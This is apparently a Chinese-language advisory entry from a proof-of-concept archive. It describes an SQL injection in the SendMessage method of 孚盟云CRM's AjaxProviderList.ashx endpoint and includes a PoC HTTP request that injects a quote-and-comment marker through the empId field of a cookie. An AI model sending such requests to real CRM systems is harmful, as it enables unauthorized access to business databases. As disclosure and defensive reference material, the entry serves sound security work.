---
title: 孚盟云CRM /m/Dingding/Ajax/AjaxProviderList.ashx SendMessage SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#Fumeng
biupoc_url: https://poc.biu.life/ti/t7E6FdQbkNvGb1QoQD705WUXSRBrvwbOh39z_C5ynKUvAqQor29SikaaCNnMEH_cHJMUjkU12obkMTTsytQBTy9oDToRFJbnTPMzwv7-nNWAzlibtwAPgsYpFP7bJTheaLF_qFk
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxProviderList-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxsenddingdingmessage%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://blog.csdn.net/qq_48368964/article/details/142616458
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
---

# 孚盟云CRM /m/Dingding/Ajax/AjaxProviderList.ashx SendMessage SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t7E6FdQbkNvGb1QoQD705WUXSRBrvwbOh39z_C5ynKUvAqQor29SikaaCNnMEH_cHJMUjkU12obkMTTsytQBTy9oDToRFJbnTPMzwv7-nNWAzlibtwAPgsYpFP7bJTheaLF_qFk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

孚盟云 CRM 系统中，/m/Dingding/Ajax/AjaxProviderList.ashx 接口的 SendMessage 方法存在 SQL 注入漏洞，该接口在处理用户传入参数时未进行有效的过滤和参数化处理，攻击者可构造恶意 SQL 语句注入后台数据库查询，从而在未授权的情况下获取数据库中的敏感信息。

## PoC

```http
POST /m/Dingding/Ajax/AjaxProviderList.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 20
Cookie: UserCookie={"empId":"'SQLI_POC--","corpId": "1"}

method=SendMessage
```

独立文件：[`pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxproviderlist-ashx-sendmessage-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxproviderlist-ashx-sendmessage-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fumeng
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxProviderList-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxsenddingdingmessage%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://blog.csdn.net/qq_48368964/article/details/142616458
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
